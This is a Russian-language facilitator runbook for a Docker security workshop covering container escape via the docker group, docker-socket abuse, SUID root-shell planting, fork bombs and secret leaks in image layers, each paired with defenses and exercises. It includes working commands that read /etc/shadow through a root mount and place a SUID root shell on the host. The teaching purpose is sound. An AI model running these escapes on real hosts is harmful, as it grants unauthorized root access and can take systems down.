# 🎬 RUNBOOK ведущего — Docker: векторы атак

Сценарий на ~90–100 минут (растягивается до 120 за счёт практики).

**Модель проведения:** вы **не переключаетесь в терминал** — на слайдах уже лежит
**реальный вывод**, снятый заранее (`demos/_captured-output.txt`). Зал угадывает
результат — вы листаете к нему. **Безопасные (🟢) команды студенты повторяют у себя.**
Каждый вектор завершается **hands-on упражнением** (`exercises/0X-*/`).

| Знак | Значение |
|------|----------|
| 🟢 | Безопасно. Вывод на слайде; повторяйте локально (в т.ч. WSL2). |
| 🟡 | Условно: нужен `sudo` / медленно / чистит за собой. |
| 🔴 | Опасно. **Только снятый вывод.** Не запускать на рабочей машине. |

> Обновить цифры на слайдах: `bash demos/capture.sh` — пересоберёт вывод 🟢/🟡-демо
> на вашей машине (SUID-бинарь скрипт удаляет сам). Опасные варианты туда не входят.

---

## Тайминг

| Блок | Мин | Что происходит |
|------|----:|----------------|
| Вступление + ice-breaker квиз | 10 | правила, знаки 🟢🟡🔴, запуск квиза |
| Ч.0 — контейнер = root | 5 | `uname` + `id`: фундамент всех атак |
| Вектор 1 — группа docker | 15 | теория → 🔴 демо → защита → 🛠️ практика 7 мин |
| Вектор 2 — docker socket | 15 | теория → 🔴 демо → Tesla/2375 → защита → 🛠️ практика 6 мин |
| **Перерыв** | 10 | — |
| Вектор 3 — SUID | 15 | SUID → 🔴 демо → userns/nosuid → 🛠️ практика 6 мин |
| Вектор 4 — fork bomb | 12 | разбор → 🟢 демо лимитов → защита → 🛠️ практика 5 мин |
| Вектор 5 — разведка (бонус) | 5 | 🟢 демо history → Trivy-нюанс → защита |
| Итоги + финальный квиз | 10 | чек-лист, defense-in-depth, квиз, ДЗ |

---

## Правило вовлечения

Перед **каждым** демо: показать команду, спросить зал «что выведет / сработает /
сколько будет», дать 5–10 секунд — и **только потом** листнуть к снятому выводу (он под
`<v-click>`). Для 🟢-команд добавляйте: «у кого ноутбук — повторите прямо сейчас».

Сквозная метафора: **один сейф (хост), четыре отмычки.** Возвращайтесь к ней в итогах.

---

## Ч.0 — Контейнер = root (фундамент)

**🟢 Разминка-демо.** Вопрос: «Совпадёт ли ядро? Под кем бежит контейнер?»
```bash
uname -a
docker run --rm alpine uname -a       # то же ядро, отличается лишь hostname
docker run --rm alpine id             # uid=0(root)
```
Поинт: контейнер = root, `user` namespace общий → контейнерный root = **хостовый** root.
Это причина, по которой все 4 вектора ведут к root на хосте.

---

## Вектор 1 — группа docker = root

**🔴 Побег через монтирование корня. Только снятый вывод / учебная VM.**
```bash
docker run -it --rm -v /:/host alpine chroot /host sh   # мы в ФС хоста от root
cat /etc/shadow | head -3
docker run --rm -v /tmp:/tmp alpine sh -c "echo HACKED > /tmp/pwned.txt"
ls -la /tmp/pwned.txt                                   # владелец root
```
Поинт: доступ к демону = root. Группа docker раздаёт этот доступ.

**🛠️ Практика 1** (`exercises/01-docker-group-escape/`, 7 мин). Дебриф: где раздана
группа docker (CI-раннеры — классика).

---

## Вектор 2 — docker socket

**🔴 Управление хостом через сокет. Только снятый вывод.**
```bash
docker run -it --rm -v /var/run/docker.sock:/var/run/docker.sock docker:cli sh
docker ps                                               # виден весь хост
# CLI не нужен — сокет это HTTP API:
curl -s --unix-socket /var/run/docker.sock http://localhost/version
```
**🔴 Открытый TCP 2375** — только по слайду, ничего не открываем.
Кейс: **Tesla, февраль 2018** (RedLock) — незапароленная K8s-консоль → AWS-креды →
майнер Stratum за Cloudflare. Цифры: 2019 — >5000 открытых демонов, ~1400 без защиты;
Shodan 2023 — >6000. Червь Trend Micro (2019) скрейпит Shodan `port:2375 product:Docker`.

**🟡 Защита — socket-proxy** (в упражнении): read-only, `POST /containers/create` → 403.

**🛠️ Практика 2** (`exercises/02-docker-socket/`, 6 мин). Инсайт: убрать CLI из образа
НЕ защита (см. curl-демо). Дебриф: кто монтирует сокет? есть ли открытый 2375?

---

## Вектор 3 — SUID escalation

**🔴 SUID → root на хосте. Только снятый вывод / учебная VM.**
```bash
docker build -t suid-demo exercises/03-suid-escalation
docker run --rm -v /tmp:/persist suid-demo    # контейнер кладёт SUID-бинарь на хост
ls -la /tmp/rootshell                          # -rwsr-xr-x root root
/tmp/rootshell                                 # обычный юзер → root
```
Поинт: работает из-за общего `user` namespace (контейнерный root = хостовый root).
SUID не зависит от capabilities — cap-drop не спасает.

**Защита (важно, проверено вживую):**
- ✅ `userns-remap` — владелец файла становится **100000** (НЕ 165536 — это размер
  диапазона из `/etc/subuid`). Прямой фикс.
- ✅ `nosuid` на монтировании общего тома.
- ⚠️ `--no-new-privileges` **НЕ** фикс этого вектора: он гасит SUID *внутри* контейнера,
  но не мешает юзеру хоста запустить уже разложенный файл. (Частая ошибка методичек —
  в т.ч. в исходном материале.)

**🛠️ Практика 3** (`exercises/03-suid-escalation/`, 6 мин). ⚠️ Задание с userns-remap
рестартит docker daemon — предупредите, что это уронит запущенные контейнеры.

---

## Вектор 4 — fork bomb (DoS)

**🟢 Механизм лимита (безопасно, повторяйте).** Вопрос: «Сколько процессов без лимита?»
```bash
docker run --rm --pids-limit 30 alpine cat /sys/fs/cgroup/pids.max   # 30
docker run --rm            alpine cat /sys/fs/cgroup/pids.max         # ~23985
cat /proc/sys/kernel/pid_max                                         # 4194304 (общий пул)
```
**🟡 Сам bomb — ТОЛЬКО с лимитом.**
```bash
docker build -t forkbomb exercises/04-fork-bomb
docker run -d --name bomb-test --pids-limit 30 --memory 64m --cpus 0.25 forkbomb
docker rm -f bomb-test
# 🔴 docker run forkbomb  БЕЗ ЛИМИТА — НЕ запускать (в WSL2 вешает весь дистрибутив)
```
Вопрос: «Какой `--pids-limit`?» → сколько нужно сервису + запас (часто 100–512).

**🛠️ Практика 4** (`exercises/04-fork-bomb/`, 5 мин). Дебриф: выбор pids-limit под сервис.

---

## Вектор 5 — разведка образов (бонус)

**🟢 «Удалённый» секрет остаётся. Повторяйте.**
```bash
docker build -t leaky-app -f exercises/05-image-recon/Dockerfile.leaky exercises/05-image-recon
docker history --no-trunc leaky-app | grep DB_PASSWORD   # секрет плейнтекстом
docker run --rm leaky-app ls /credentials.txt            # а в финальной ФС «нет»
trivy image --scanners secret leaky-app                  # удалённый секрет НЕ найдёт
```
Нюанс (проверено): Trivy secret-scan смотрит финальную ФС → удалённый секрет пропустит,
но поймает секрет, доживший до финального образа (с указанием слоя). Один сканер ≠ всё.
Защита: `--mount=type=secret` + multi-stage; уже утёк → ротировать.
Poisoning: Docker Hub 2018, `docker123321`, 17 образов, 5M+ pull'ов ≈ $90k → cosign + digest-pin.

---

## Уборка после воркшопа

```bash
docker rm -f bomb-test 2>/dev/null || true
sudo rm -f /tmp/rootshell /tmp/pwned.txt /etc/sudoers.d/pwned 2>/dev/null || true
docker rmi suid-demo forkbomb leaky-app 2>/dev/null || true
# если включали userns-remap:
sudo rm -f /etc/docker/daemon.json && sudo systemctl restart docker
docker ps -a    # проверить, что ничего лишнего не висит
```

> ⚠️ `/tmp/rootshell` — это рабочий root-шелл. Если остался — удалите обязательно
> (`sudo rm -f /tmp/rootshell`, либо запустите его и `rm` изнутри — он root).

---

## WSL2 — что важно помнить

- 🧊 `uname` покажет `...-microsoft-standard-WSL2` и на хосте, и в контейнере — это
  **усиливает** демо общего ядра (одинаковая строка).
- 🧊 `/etc/shadow` внутри WSL — линуксовый; аккаунты часто с `*` (locked), не хэши. На
  боевом хосте здесь были бы `$6$…`. Escape-демо держите как снятый вывод.
- 🧊 Fork-бомба без лимита вешает **весь дистрибутив** WSL, а не один терминал. Только
  с `--pids-limit` или на отдельной VM.
- 🧊 `docker stats` в WSL2 иногда показывает `0B` память — для демо лимита используем
  `cat /sys/fs/cgroup/pids.max` (надёжно).
- 🧊 `sudo` в WSL может требовать пароль — учтите в демо с `nsenter`/userns-remap.

---

## 🧰 Установка инструментов

```bash
# Docker
curl -fsSL https://get.docker.com | sh
sudo usermod -aG docker $USER          # ⚠️ группа docker = root (Вектор 1!)

# gcc (для SUID-демо; либо собирается внутри образа), capsh, trivy
sudo apt-get install -y gcc libcap2-bin
curl -sfL https://raw.githubusercontent.com/aquasecurity/trivy/main/contrib/install.sh \
  | sudo sh -s -- -b /usr/local/bin

# dive / docker-bench — через docker run (см. слайды)
docker run --rm -it -v /var/run/docker.sock:/var/run/docker.sock wagoodman/dive <image>
```

---

## 🚩 Справочник флагов

**`docker run`:** `--rm` удалить после выхода · `-d` фон · `-it` интерактивно ·
`-v SRC:DST` монтирование · `--privileged` все caps + `/dev` · `--pids-limit N` лимит
процессов · `--memory M` / `--cpus N` лимиты RAM/CPU ·
`--security-opt=no-new-privileges` запрет эскалации (внутри контейнера) ·
`--user UID` не root · `--read-only` rootfs только на чтение.

**Прочее:** `chroot DIR sh` сменить корень · `curl --unix-socket ... /version` Docker API
без CLI · `chmod 4755` выставить SUID · `find / -perm -4000` найти SUID ·
`cat /sys/fs/cgroup/pids.max` лимит PID · `docker history --no-trunc` слои + команды ·
`docker save | tar -x` / `dive` достать файлы из слоёв ·
`trivy image --scanners secret` секреты в образе · `cosign verify` / `@sha256:` подпись/pin.
